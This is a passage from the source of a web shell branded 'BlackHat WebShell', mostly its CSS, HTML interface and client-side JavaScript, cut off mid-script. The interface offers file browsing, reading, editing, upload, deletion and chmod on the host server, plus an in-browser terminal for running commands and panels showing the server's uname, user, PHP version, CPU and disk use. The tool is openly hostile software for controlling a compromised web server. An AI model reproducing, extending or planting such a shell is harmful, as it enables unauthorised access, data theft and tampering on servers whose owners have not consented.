#sysbar .df{font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;font-size:11px;color:var(--acc2);font-weight:500}
#sysbar .df.ok{color:var(--ok)}

#sortbar{display:flex;align-items:center;gap:12px;padding:10px 14px;background:var(--bg2);border-bottom:1px solid var(--line);
 font-size:12.5px;color:var(--dim);flex-wrap:wrap}
#sortbar label{display:inline-flex;align-items:center;gap:7px;font-weight:500;color:var(--fg2)}
#sortbar input[type="text"],#sortbar input#filter2{background:var(--input-bg);border:1px solid var(--line2);border-radius:8px;
 color:var(--fg);padding:7px 12px;font-size:12.5px;min-width:140px}
#sortbar select,#sortbar input[type="number"]{background:var(--bg3);border:1px solid var(--line2);border-radius:8px;
 color:var(--fg);padding:7px 12px;font-size:12.5px;cursor:pointer}
#sortbar select:focus,#sortbar input:focus{border-color:var(--acc);outline:0}
#sortbar .cnt{margin-left:auto;color:var(--fg2);font-variant-numeric:tabular-nums;font-weight:500}
#sortbar .cnt b{color:var(--acc2)}
#sortbar .clock{display:inline-flex;align-items:center;gap:7px;padding:6px 12px;border-radius:999px;
 background:var(--bg3);border:1px solid var(--line2);color:var(--fg);font-weight:600;font-variant-numeric:tabular-nums;
 user-select:none;-webkit-user-select:none}
#sortbar .clock svg{width:14px;height:14px;opacity:.85;flex-shrink:0}
#sortbar .clock #sclock{letter-spacing:.02em}


#dirtabs{display:flex;align-items:center;gap:6px;padding:6px 12px;background:var(--bg2);border-bottom:1px solid var(--line);overflow-x:auto;flex-shrink:0}
.dtab{display:inline-flex;align-items:center;gap:6px;padding:6px 12px;border-radius:8px;background:#1a9e8f;color:#fff;font-size:12.5px;font-weight:600;cursor:pointer;white-space:nowrap;border:0;transition:.12s}
.dtab:hover{filter:brightness(1.08)}
.dtab.act{box-shadow:0 0 0 2px rgba(26,158,143,.35)}
.dtab .dx{opacity:.7;margin-left:4px;font-weight:700}
.dtab .dx:hover{opacity:1}
.dtab.add{background:#8b1e2d;color:#fff}
.dtab.add:hover{background:#a52436}
#pager{display:flex;align-items:center;justify-content:center;gap:6px;padding:10px 12px;background:var(--bg2);border-top:1px solid var(--line);flex-wrap:wrap}
#pager button{min-width:34px;height:30px;padding:0 10px;border-radius:7px;border:1px solid var(--line2);background:var(--bg3);color:var(--fg2);cursor:pointer;font-size:12px}
#pager button.act{background:var(--acc);border-color:var(--acc);color:#fff}
#pager button:disabled{opacity:.35;cursor:default}
#pager .pinfo{color:var(--dim);font-size:12px;margin:0 8px}
#actbar{
  padding:18px 16px 28px;margin-bottom:8px;background:var(--bg2);border-top:1px solid var(--line);
  display:flex;flex-direction:column;align-items:center;gap:14px;
}
#actbar .arow{display:flex;flex-wrap:wrap;gap:14px 20px;justify-content:center;width:100%;max-width:1100px}
#actbar .af{display:flex;flex-direction:column;align-items:flex-start;gap:5px}
#actbar .af label{color:#2ec4b6;font-size:11.5px;font-weight:600;letter-spacing:.02em}
body.light #actbar .af label{color:#0f766e}
#actbar .af .row{display:flex;align-items:center;gap:8px}
#actbar input[type=text],#actbar input:not([type]){
  background:var(--input-bg);border:1px solid var(--line2);border-radius:8px;color:var(--fg);
  padding:8px 12px;font-size:12.5px;width:170px;min-width:0}
#actbar input:focus{border-color:#2ec4b6;outline:0;box-shadow:0 0 0 3px rgba(46,196,182,.15)}
#actbar .go{
  width:32px;height:32px;border-radius:50%;border:0;background:linear-gradient(145deg,#2ec4b6,#1a9e8f);
  cursor:pointer;color:#fff;display:inline-flex;align-items:center;justify-content:center;
  flex-shrink:0;box-shadow:0 2px 8px rgba(46,196,182,.35);transition:transform .12s ease,box-shadow .12s ease,filter .12s}
#actbar .go:hover{transform:scale(1.08);filter:brightness(1.08);box-shadow:0 4px 14px rgba(46,196,182,.45)}
#actbar .go:active{transform:scale(.96)}
#actbar .go svg{width:14px;height:14px;display:block}
body.light #actbar .go{background:linear-gradient(145deg,#14b8a6,#0d9488);box-shadow:0 2px 8px rgba(13,148,136,.3)}
#actbar .execbox{text-align:center}
#actbar .execbox .elbl{color:#2ec4b6;font-size:11.5px;margin-bottom:8px;font-weight:600}
body.light #actbar .execbox .elbl{color:#0f766e}
#actbar .termbtn{
  display:inline-flex;align-items:center;gap:8px;background:var(--bg3);border:1px solid var(--line2);
  border-radius:10px;padding:10px 32px;color:#3ddc84;font-weight:700;cursor:pointer;font-size:13px;transition:.12s}
#actbar .termbtn:hover{border-color:#3ddc84;background:rgba(61,220,132,.08)}
body.light #actbar .termbtn{color:#059669}
#actbar .uprow{display:flex;flex-direction:column;align-items:center;gap:8px}
#actbar .uprow .ulbl{color:#2ec4b6;font-size:11.5px;font-weight:600}
body.light #actbar .uprow .ulbl{color:#0f766e}
#actbar .uprow .ufile{
  display:inline-flex;align-items:stretch;border:1px solid var(--line2);border-radius:10px;overflow:hidden;background:var(--bg3)}
#actbar .uprow .ufile span{
  padding:9px 16px;color:var(--dim);font-size:12.5px;min-width:160px;max-width:260px;
  white-space:nowrap;overflow:hidden;text-overflow:ellipsis;display:flex;align-items:center}
#actbar .uprow .ufile button{
  background:#1a5f7a;color:#fff;border:0;padding:9px 18px;cursor:pointer;font-size:12.5px;
  font-weight:600;white-space:nowrap;transition:.12s}
#actbar .uprow .ufile button:hover{background:#247a9c}
body.light #actbar .uprow .ufile button{background:#0d9488}
body.light #actbar .uprow .ufile button:hover{background:#0f766e}
body.light #dirtabs{background:var(--bg2)}
body.light #pager{background:var(--bg2)}
body.light #dirtabs{background:var(--bg2)}
body.light #pager{background:var(--bg2)}


#ctx{position:fixed;z-index:9800;min-width:200px;background:#0f2744;border:1px solid #1e3a5f;border-radius:8px;
  box-shadow:0 12px 40px rgba(0,0,0,.55);padding:6px 0;display:none;font-size:13px}
body.light #ctx{background:#1e3a5f;border-color:#2a4a6f}
#ctx button{display:block;width:100%;text-align:left;padding:8px 16px;background:none;border:0;color:#dce8f5;
  cursor:pointer;font-size:13px}
#ctx button:hover{background:#1a4a7a;color:#fff}
#ctx button.danger{color:#ff8a8a}
#ctx button.danger:hover{background:#5a1a1a}
#ctx hr{border:0;border-top:1px solid #1e3a5f;margin:4px 0}
#twbtns .wb svg{display:block;pointer-events:none}
#thint{pointer-events:none;opacity:.7;white-space:nowrap;font-size:10px !important}
</style>
</head><body>

<div id="loader"><img src="<?php echo $HAT; ?>" alt=""><div class="lname">BlackHat WebShell</div><div class="lsub" id="bootmsg">reading filesystem…</div>
<div id="lprog"><i id="lpf"></i></div></div>

<div id="head">
  <img src="<?php echo $HAT; ?>" alt="">
  <span id="brand">BlackHat <i>WebShell</i></span>
  <span id="hstat"></span>
  <button class="ib" id="themeBtn" onclick="toggleTheme()" title="Toggle light / dark theme">
    <svg id="themeIcon" viewBox="0 0 20 20" width="16" height="16" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><circle cx="10" cy="10" r="3.5"/><path d="M10 2.5v1.5M10 16v1.5M2.5 10h1.5M16 10h1.5M4.6 4.6l1.1 1.1M14.3 14.3l1.1 1.1M4.6 15.4l1.1-1.1M14.3 5.7l1.1-1.1"/></svg>
  </button>
</div>

<div id="dirtabs"></div>
<div id="pb">
  <button class="ib" id="navBack" onclick="navBack()" title="Back" disabled><svg viewBox="0 0 20 20" width="15" height="15" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round"><path d="M12.5 4.5L7 10l5.5 5.5"/></svg></button>
  <button class="ib" id="navFwd" onclick="navFwd()" title="Forward" disabled><svg viewBox="0 0 20 20" width="15" height="15" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round"><path d="M7.5 4.5L13 10l-5.5 5.5"/></svg></button>
  <button class="ib hm" onclick="fm.home()" title="home directory"><svg viewBox="0 0 20 20" width="16" height="16" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><path d="M3 9.5L10 3.5l7 6"/><path d="M5 9v7.5h10V9"/></svg></button>
  <span id="crumb"></span>
  <input id="pbin" spellcheck="false">
  <button class="ib" onclick="fm.up()" title="up one level"><svg viewBox="0 0 20 20" width="16" height="16" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round"><path d="M10 15V5M5.5 9.5L10 5l4.5 4.5"/></svg></button>
  <button class="ib" onclick="editPath()" title="type a path"><svg viewBox="0 0 20 20" width="15" height="15" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"><path d="M13.5 3.5l3 3L7 16H4v-3z"/></svg></button>
  <button class="ib" onclick="fm.reload()" title="refresh"><svg viewBox="0 0 20 20" width="16" height="16" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M16 10a6 6 0 1 1-1.8-4.3"/><path d="M16 4.5V9h-4.5"/></svg></button>
  <button class="ib tm" id="tmb" onclick="termToggle()" title="terminal"><svg viewBox="0 0 20 20" width="16" height="16" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><rect x="2.5" y="3.5" width="15" height="13" rx="2"/><path d="M6 8l2.5 2L6 12"/><path d="M10.5 12.5H14"/></svg></button>
</div>

<div id="tb">
  <button class="btn" onclick="fm.mkfile()"><svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><path d="M5 2.5h6l4 4v11H5z"/><path d="M11 2.5v4h4"/><path d="M10 10v5M7.5 12.5h5"/></svg>New file</button>
  <button class="btn" onclick="fm.mkdir()"><svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><path d="M2.5 5.2c0-.7.5-1.2 1.2-1.2h3.6l1.4 1.8h7.6c.7 0 1.2.5 1.2 1.2v8.6c0 .7-.5 1.2-1.2 1.2H3.7c-.7 0-1.2-.5-1.2-1.2z"/><path d="M10 9v5M7.5 11.5h5"/></svg>New folder</button>
  <button class="btn p" onclick="document.getElementById('upf').click()"><svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round"><path d="M10 15V5M5.5 9.5L10 5l4.5 4.5"/><path d="M3.5 16.5h13"/></svg>Upload</button>
  <input type="file" id="upf" multiple style="display:none">
  <span class="sep"></span>
  <span id="selbar"></span>
  <input id="filter" placeholder="filter this folder…">
</div>

<div id="sysbar"></div>
<div id="sortbar">
  <label>Filter <input id="filter2" type="text" placeholder="Filter name…" style="width:150px"></label>
  <label>Sort By
    <select id="sortKey">
      <option value="n">Name</option>
      <option value="s">Size</option>
      <option value="m">Modify</option>
      <option value="p">Perms</option>
    </select>
  </label>
  <label>Direction
    <select id="sortDir">
      <option value="1">Ascending</option>
      <option value="-1">Descending</option>
    </select>
  </label>
  <label>Limit
    <input id="sortLimit" type="number" min="0" step="10" placeholder="0 = all" style="width:72px" value="0" title="Hard limit before paging (0 = all, still 200/page)">
  </label>
  <span class="clock" title="Local time">
    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round"><circle cx="12" cy="12" r="8.5"/><path d="M12 7.5v5l3 2"/></svg>
    <span id="sclock">--:--:--</span>
  </span>
  <span class="cnt">Files Count: <b id="fcnt">0</b></span>
</div>

<main><div class="tw" id="wrap"></div></main>

<div id="win">
  <div id="wbar">
    <span id="wolabel">Open files</span>
    <div id="wtabstrip"></div>
    <div id="wbtns">
      <button class="wb" id="winMinBtn" onclick="winMin()" title="minimize"><svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round"><path d="M5 13h10"/></svg></button>
      <button class="wb" onclick="winMax()" title="maximize"><svg viewBox="0 0 20 20" width="13" height="13" fill="none" stroke="currentColor" stroke-width="1.7"><rect x="5" y="5" width="10" height="10" rx="1.5"/></svg></button>
      <button class="wb x" onclick="winClose()" title="close"><svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round"><path d="M6 6l8 8M14 6l-8 8"/></svg></button>
    </div>
  </div>
  <div id="wbody">
    <div id="winfo">
      <span class="k">name</span><span class="v" id="ednm"></span>
      <span class="k">size</span><span class="v" id="edsz"></span>
      <span class="k">perms</span><span class="v" id="edpm"></span>
      <span class="k">dir</span><span class="v" id="eddir"></span>
      <span id="wacts">
        <button class="btn p" onclick="fm.save()">Save</button>
        <button class="btn" onclick="fm.dlCur()">Download</button>
        <button class="btn" onclick="winClose()">Close</button>
      </span>
    </div>
    <div class="edw"><div id="edln"></div><div class="edcode"><pre id="edhl" aria-hidden="true"></pre><textarea id="edtx" spellcheck="false"></textarea></div></div>
    <div id="wfoot"><span id="edst"></span><span id="edpos"></span></div>
  </div>
</div>

<div id="pager"></div>
<div id="actbar">
  <div class="arow">
    <div class="af"><label>Make File :</label><div class="row"><input id="af_file" type="text" placeholder="filename.php"><button class="go" onclick="afMakeFile()" title="create"><svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"><path d="M4 10h11"/><path d="M11 5l5 5-5 5"/></svg></button></div></div>
    <div class="af"><label>Make Dir :</label><div class="row"><input id="af_dir" type="text" placeholder="foldername"><button class="go" onclick="afMakeDir()" title="create"><svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"><path d="M4 10h11"/><path d="M11 5l5 5-5 5"/></svg></button></div></div>
    <div class="af"><label>Delete :</label><div class="row"><input id="af_del" type="text" placeholder="name"><button class="go" onclick="afDelete()" title="delete"><svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"><path d="M4 10h11"/><path d="M11 5l5 5-5 5"/></svg></button></div></div>
    <div class="af"><label>Chmod :</label><div class="row"><input id="af_chmod" type="text" placeholder="0644 file"><button class="go" onclick="afChmod()" title="chmod"><svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"><path d="M4 10h11"/><path d="M11 5l5 5-5 5"/></svg></button></div></div>
  </div>
  <div class="arow">
    <div class="af" style="min-width:280px"><label>Change Dir :</label><div class="row"><input id="af_cd" type="text" style="width:260px" placeholder="/path/to/dir"><button class="go" onclick="afCd()" title="go"><svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"><path d="M4 10h11"/><path d="M11 5l5 5-5 5"/></svg></button></div></div>
    <div class="af" style="min-width:280px"><label>Read File :</label><div class="row"><input id="af_read" type="text" style="width:260px" placeholder="/path/to/file"><button class="go" onclick="afRead()" title="read"><svg viewBox="0 0 20 20" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"><path d="M4 10h11"/><path d="M11 5l5 5-5 5"/></svg></button></div></div>
  </div>
  <div class="execbox">
    <div class="elbl">Execute :</div>
    <button class="termbtn" onclick="termToggle()">💻 Terminal</button>
  </div>
  <div class="uprow">
    <div class="ulbl">Upload file</div>
    <div class="ufile">
      <span id="af_upname">No file chosen</span>
      <button type="button" onclick="document.getElementById('upf').click()">Choose a file</button>
    </div>
  </div>
</div>
<footer id="foot">
  <span id="fcount"></span><span id="ffree"></span><span id="fsel"></span>
  <span style="margin-left:auto" id="fstat"></span>
</footer>

<div id="mbk"></div>
<div id="modal"><div id="mt"></div><input id="mi" spellcheck="false">
<div id="mb"><button class="btn" id="mc">Cancel</button><button class="btn p" id="mo">OK</button></div></div>

<div id="termwin">
  <div id="twbar">
    <span id="twlabel">Terminal</span>
    <div id="ttabstrip"></div>
    <div id="twbtns">
      <button class="wb plus" onclick="termNewTab()" title="New tab">
        <svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><path d="M10 4v12M4 10h12"/></svg>
      </button>
      <button class="wb" id="termMinBtn" onclick="termMin()" title="minimize">
        <svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round"><path d="M5 13h10"/></svg>
      </button>
      <button class="wb" onclick="termMax()" title="maximize">
        <svg viewBox="0 0 20 20" width="13" height="13" fill="none" stroke="currentColor" stroke-width="1.7"><rect x="5" y="5" width="10" height="10" rx="1.5"/></svg>
      </button>
      <button class="wb x" onclick="termClose()" title="close">
        <svg viewBox="0 0 20 20" width="14" height="14" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round"><path d="M6 6l8 8M14 6l-8 8"/></svg>
      </button>
    </div>
  </div>
  <div id="twbody">
    <div id="tout"></div>
    <div id="tin">
      <span class="pr" id="tpr">user $</span>
      <div class="inwrap">
        <span id="tghost"></span>
        <input id="termIn" spellcheck="false" autocomplete="off">
      </div>
      <span id="thint">TAB complete · ↑↓ history · Ctrl+T new tab</span>
    </div>
  </div>
</div>

<div id="ctx"></div>
<div id="toast"><i id="ttimer"></i></div>

<script>
function $(id){ return document.getElementById(id); }
function esc(s){ return String(s==null?'':s).replace(/[&<>"']/g,function(c){
  return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]; }); }
function sz(b){ b=+b||0; if(b<1024) return b+' B';
  if(b<1048576) return (b/1024).toFixed(1)+' KB'; if(b<1073741824) return (b/1048576).toFixed(1)+' MB';
  return (b/1073741824).toFixed(2)+' GB'; }
function fdate(t){ var d=new Date(t*1000), q=function(x){return x<10?'0'+x:x;};
  return d.getFullYear()+'-'+q(d.getMonth()+1)+'-'+q(d.getDate())+' '+q(d.getHours())+':'+q(d.getMinutes()); }
function jq(s){ return String(s).replace(/\\/g,'\\\\').replace(/'/g,"\\'"); }
function extOf(n){ n=String(n); var i=n.lastIndexOf('.'); return i<0?'':n.slice(i+1).toLowerCase(); }

/* ============ theme ============ */
var THEME_ICON_SUN='<circle cx="10" cy="10" r="3.5"/><path d="M10 2.5v1.5M10 16v1.5M2.5 10h1.5M16 10h1.5M4.6 4.6l1.1 1.1M14.3 14.3l1.1 1.1M4.6 15.4l1.1-1.1M14.3 5.7l1.1-1.1"/>';
var THEME_ICON_MOON='<path d="M15.5 11.2A6.2 6.2 0 0 1 8.8 4.5 6.5 6.5 0 1 0 15.5 11.2z"/>';
function applyTheme(light){
  /* disable transitions briefly so theme swap is instant (no lag) */
  document.documentElement.classList.add('noanim');
  document.body.classList.toggle('light',!!light);
  var ic=$('themeIcon');
  if(ic) ic.innerHTML=light?THEME_ICON_MOON:THEME_ICON_SUN;
  try{ localStorage.setItem('bh_theme',light?'light':'dark'); }catch(e){}
  try{ localStorage.setItem('bh_progress', JSON.stringify(Object.assign(JSON.parse(localStorage.getItem('bh_progress')||'{}'),{theme:light?'light':'dark'}))); }catch(e){}
  requestAnimationFrame(function(){ requestAnimationFrame(function(){ document.documentElement.classList.remove('noanim'); }); });
}
function toggleTheme(){ applyTheme(!document.body.classList.contains('light')); }
(function(){
  var pref=null;
  try{ pref=localStorage.getItem('bh_theme'); }catch(e){}
  if(pref==='light') applyTheme(true);
  else applyTheme(false);
})();

var tT=null;
function toast(m,bad){
  var t=$('toast');
  t.innerHTML='<i id="ttimer"></i>';
  t.appendChild(document.createTextNode(m));
  t.className=''; void t.offsetWidth;
  t.className='on '+(bad?'bad':'good');
  clearTimeout(tT); tT=setTimeout(function(){ t.className=''; },2000);
}
function showErr(m){ toast(m,true); }

/* ============ shell modals ============ */
function bhPrompt(title,def,cb){
  var bk=$('mbk'), m=$('modal'), i=$('mi');
  $('mt').textContent=title; i.value=def||''; i.style.display='block';
  $('mc').textContent='Cancel'; $('mo').textContent='OK'; $('mo').className='btn p';
  bk.className='on'; m.className='on';
  setTimeout(function(){ i.focus(); i.select(); },30);
  function close(v){ bk.className=''; m.className='';
    $('mo').onclick=$('mc').onclick=i.onkeydown=null; bk.onclick=null; cb(v); }
  $('mo').onclick=function(){ close(i.value.trim()); };
  $('mc').onclick=function(){ close(null); };
  i.onkeydown=function(e){ if(e.key==='Enter') $('mo').onclick();
    if(e.key==='Escape') close(null); };
  bk.onclick=function(){ close(null); };
}
function bhConfirm(title,cb){
  var bk=$('mbk'), m=$('modal'), i=$('mi');
  $('mt').textContent=title; i.style.display='none';
  $('mc').textContent='Cancel'; $('mo').textContent='Delete'; $('mo').className='btn d';
  bk.className='on'; m.className='on';
  function close(v){ bk.className=''; m.className='';
    $('mo').onclick=$('mc').onclick=null; bk.onclick=null; cb(v); }
  $('mo').onclick=function(){ close(true); };
  $('mc').onclick=function(){ close(false); };
  bk.onclick=function(){ close(false); };
}

/* ============ api: params ALWAYS in the url, body only when big/mutating ============ */
function api(act,params){
  var q=new URLSearchParams(); q.set('act',act); q.set('path',CWD);
  if(params) for(var k in params){ if(params[k]==null) continue; q.set(k,params[k]); }
  var get=(act==='ls'||act==='read'||act==='stat');
  var qs=q.toString();
  var post=!get||(qs.length>1400);
  var o={method:post?'POST':'GET',cache:'no-store'};
  var url=location.pathname;
  if(!post){ url+='?'+qs; }
  else{
    o.headers={'Content-Type':'application/x-www-form-urlencoded'};
    o.body=qs;
    if(qs.length<=6000) url+='?'+qs;
    else { var s=new URLSearchParams(); s.set('act',act); s.set('path',CWD); url+='?'+s.toString(); }
  }
  return fetch(url,o)
    .then(function(r){ return r.text().then(function(t){ return {s:r.status,t:t}; }); })
    .then(function(x){
      var t=x.t, a=t.indexOf('{'), b=t.lastIndexOf('}');
      if(a<0||b<0) throw new Error('HTTP '+x.s+' not json: '+t.replace(/\s+/g,' ').slice(0,220));
      var j; try{ j=JSON.parse(t.slice(a,b+1)); }
      catch(e){ throw new Error('HTTP '+x.s+' bad json: '+t.slice(a,a+220)); }
      if(j.ok===false) throw new Error(j.err||'error');
      return j;
    });
}

var STT=null;
function progressSnapshot(){
  return {
    cwd:CWD,
    tabs:TABS.map(function(t){ return t.file; }),
    theme: document.body.classList.contains('light')?'light':'dark',
    termOpen: !!( $('termwin') && $('termwin').classList.contains('on') && !TMIN ),
    termMin: !!TMIN,
    termTabs: TSESS.map(function(t){ return {title:t.title,cwd:t.cwd}; }),
    termAct: TACT,
    winOpen: !!( $('win') && $('win').classList.contains('on') && !WMIN ),
    filter: FILTER||''
  };
}
function stSave(){ clearTimeout(STT);
  STT=setTimeout(function(){
    var snap=progressSnapshot();
    try{ localStorage.setItem('bh_progress', JSON.stringify(snap)); }catch(e){}
    api('state',{state:JSON.stringify(snap)}).catch(function(){});
  },80);
}
function stLoad(){
  /* prefer local instant progress, then server */
  var local=null;
  try{ local=JSON.parse(localStorage.getItem('bh_progress')||'null'); }catch(e){}
  return api('state',{}).then(function(r){
    var remote=null;
    try{ remote=JSON.parse(r.state||'null'); }catch(e){}
    /* merge: remote wins for cwd/tabs if present, local fills gaps */
    if(remote && local) return Object.assign({}, local, remote);
    return remote||local;
  }).catch(function(){ return local; });
}

function parseHash(){ var q={},h=location.hash.replace(/^#/,'');
  h.split('&').forEach(function(kv){ if(!kv) return; var i=kv.indexOf('=');
    q[i<0?kv:kv.slice(0,i)] = i<0?'':decodeURIComponent(kv.slice(i+1)); });
  return q; }
function pushHash(o){ var p=[]; for(var k in o) p.push(k+'='+encodeURIComponent(o[k]).replace(/%2F/g,'/'));
  var s='#'+p.join('&'); if(s===LAST) return; LAST=s;
  try{ history.pushState(null,'',s); }catch(e){ location.hash=s; } }

/* ============ header chips ============ */
var I_CPU='<svg viewBox="0 0 24 24" fill="none" stroke="#ff4d5e" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 3.5v2.5M15 3.5v2.5M9 18v2.5M15 18v2.5M3.5 9h2.5M3.5 15h2.5M18 9h2.5M18 15h2.5"/><rect x="10" y="10" width="4" height="4" rx="0.8" fill="#ff4d5e" opacity=".35"/></svg>';
var I_DISK='<svg viewBox="0 0 24 24" fill="none" stroke="#5ce0a0" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><ellipse cx="12" cy="6" rx="8" ry="3"/><path d="M4 6v6c0 1.7 3.6 3 8 3s8-1.3 8-3V6"/><path d="M4 12v6c0 1.7 3.6 3 8 3s8-1.3 8-3v-6"/></svg>';
var I_USER='<svg viewBox="0 0 24 24" fill="none" stroke="#6cb0ff" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="8" r="3.8"/><path d="M5 19.5c1.4-3.6 3.9-5.2 7-5.2s5.6 1.6 7 5.2"/></svg>';
var I_PHP='<svg viewBox="0 0 24 24" fill="none"><rect x="2" y="6" width="20" height="12" rx="6" fill="#777bb3" opacity=".2"/><rect x="2" y="6" width="20" height="12" rx="6" stroke="#8892bf" stroke-width="1.5"/><text x="12" y="14.5" text-anchor="middle" font-size="7.5" font-weight="800" fill="#a5b0e0" font-family="ui-sans-serif,system-ui,sans-serif">PHP</text></svg>';
var I_LINUX='<svg viewBox="0 0 24 24"><path d="M12 3c-2.2 0-3.5 1.7-3.5 3.8 0 1.4-.5 2.6-1.3 3.9-.9 1.4-1.9 2.9-1.9 4.7 0 .9.5 1.4 1.3 1.3-.2.7.3 1.3 1.1 1.3.1.8.8 1.3 1.8 1.1.4.7 1.5 1 2.8 1s2.4-.3 2.8-1c1 .2 1.7-.3 1.8-1.1.8.1 1.3-.4 1.1-1.3.8.1 1.3-.4 1.3-1.3 0-1.8-1-3.3-1.9-4.7-.8-1.3-1.3-2.5-1.3-3.9C15.5 4.7 14.2 3 12 3z" fill="#f0c14b"/><circle cx="9.7" cy="8.2" r="1.05" fill="#1a1a22"/><circle cx="14.3" cy="8.2" r="1.05" fill="#1a1a22"/><path d="M10.5 11.6l1.5.9 1.5-.9" stroke="#c47a2a" stroke-width="1.15" fill="none" stroke-linecap="round"/><path d="M9.8 15c.7.6 1.5.9 2.2.9s1.5-.3 2.2-.9" stroke="#c47a2a" stroke-width="1.2" fill="none" stroke-linecap="round"/></svg>';

function setBar(el,pct){
  if(!el) return;
  var v=(pct==null)?0:Math.max(2,Math.min(100,pct));
  el.style.width=v+'%';
  el.classList.toggle('warn',v>85);
}
function updHead(o){
  var c=$('hstat');
  if(!c.hasChildNodes()){
    c.innerHTML=
      '<span class="hs" title="'+esc(BH_INIT.uname)+'"><span class="ico linux">'+I_LINUX+'</span><span class="uname">'+esc(BH_INIT.uname)+'</span></span>'
     +'<span class="hs"><span class="ico user">'+I_USER+'</span><span class="lbl">user</span> <b>'+esc(BH_INIT.user)+'</b></span>'
     +'<span class="hs"><span class="ico php">'+I_PHP+'</span><span class="lbl">php</span> <b>'+esc(BH_INIT.php)+'</b></span>'
     +'<span class="hs" title="CPU"><span class="ico cpu">'+I_CPU+'</span><span class="hbar cpu"><i id="hbcpu"></i></span><b id="hvcpu">–</b></span>'
     +'<span class="hs" title="Disk"><span class="ico disk">'+I_DISK+'</span><span class="hbar"><i id="hbdsk"></i></span><b id="hvdsk">–</b></span>';
  }
  if(o&&o.cpu!=null) $('hvcpu').textContent=o.cpu+'%';
  if(o&&o.dused!=null) $('hvdsk').textContent=o.dused+'%';
  setBar($('hbcpu'),o&&o.cpu); setBar($('hbdsk'),o&&o.dused);
  if(o&&o.free!=null){ var fr=$('ffree'); if(fr) fr.textContent=sz(o.free)+' free'; DATA&&(DATA.free=o.free); }
}
setInterval(function(){ if(document.hidden) return;
  api('stat').then(function(o){ updHead(o); if(o&&o.info){ BH_INIT.info=o.info; renderSysInfo(o.info); } }).catch(function(){}); },4000);

/* ============ file-type icons ============ */
function tile(col,glyph){ return '<svg xmlns="http://www.w3.org/2000/svg" width="22" height="22" viewBox="0 0 24 24">'
 +'<rect x="2.5" y="2" width="19" height="20" rx="4" fill="'+col+'" opacity=".14"/>'
 +'<rect x="2.5" y="2" width="19" height="20" rx="4" fill="none" stroke="'+col+'" stroke-width="1.3" opacity=".55"/>'
 +'<g fill="none" stroke="'+col+'" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round">'+glyph+'</g></svg>'; }

var G={
 code:'<path d="M10 9.5L7.5 12l2.5 2.5"/><path d="M14 9.5L16.5 12L14 14.5"/>',
 img:'<circle cx="9" cy="9.5" r="1.3"/><path d="M5 16.5l4-4.5 3 3 2.5-2.6 4.5 4.1"/>',
 vid:'<path d="M10 8.5l6 3.5-6 3.5z"/>',
 aud:'<path d="M15 8v7a2 2 0 1 1-1.6-2V9.4L9 10.6V16a2 2 0 1 1-1.6-2V9z"/>',
 zip:'<path d="M11 3v3M13 6v3M11 9v3M13 12v3"/><circle cx="12" cy="17.5" r="1.6"/>',
 db:'<ellipse cx="12" cy="8" rx="5.5" ry="2.4"/><path d="M6.5 8v8c0 1.3 2.5 2.4 5.5 2.4s5.5-1.1 5.5-2.4V8"/>',
 txt:'<path d="M7.5 9h9M7.5 12h9M7.5 15h5"/>',
 pdf:'<path d="M7.5 9.5h9M7.5 12.5h9M7.5 15.5h5"/>',
 web:'<circle cx="12" cy="12" r="5"/><path d="M7 12h10M12 7c2.4 2.8 2.4 7.2 0 10M12 7c-2.4 2.8-2.4 7.2 0 10"/>',
 gear:'<circle cx="12" cy="12" r="2.4"/><path d="M12 6.5v2M12 15.5v2M17.5 12h-2M8.5 12h-2M16 8l-1.4 1.4M9.4 14.6L8 16M16 16l-1.4-1.4M9.4 9.4L8 8"/>',
 term:'<path d="M7 9.5l2.5 2.5L7 14.5"/><path d="M12 15h5"/>',
 font:'<path d="M8 16l4-9 4 9"/><path d="M9.4 13h5.2"/>',
 table:'<rect x="6" y="7" width="12" height="10" rx="1.4"/><path d="M6 11h12M10 7v10M14 7v10"/>',
 doc:'<path d="M9 9h6M9 12h6M9 15h3.5"/>',
